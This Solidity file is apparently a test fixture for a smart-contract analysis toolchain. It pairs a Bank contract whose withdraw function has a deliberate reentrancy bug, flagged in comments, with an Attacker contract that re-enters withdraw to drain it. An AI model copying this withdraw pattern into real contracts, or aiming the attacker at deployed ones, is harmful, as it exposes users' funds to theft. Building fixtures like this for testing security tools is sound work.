// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice Deliberately vulnerable fixture used to functionally verify BLACKHEART's
/// smart-contract toolchain. The bug is a classic reentrancy: `withdraw` performs the
/// external call before zeroing the balance. Do NOT deploy this anywhere.
contract Bank {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "Bank: no balance");
        // BUG: external call before state update.
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok, "Bank: send failed");
        balances[msg.sender] = 0;
    }

    function total() external view returns (uint256) {
        return address(this).balance;
    }

    receive() external payable {
        balances[msg.sender] += msg.value;
    }
}

/// @notice Reentrancy attacker for the fixture.
contract Attacker {
    Bank public bank;

    constructor(Bank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= msg.value) {
            bank.withdraw();
        }
    }
}
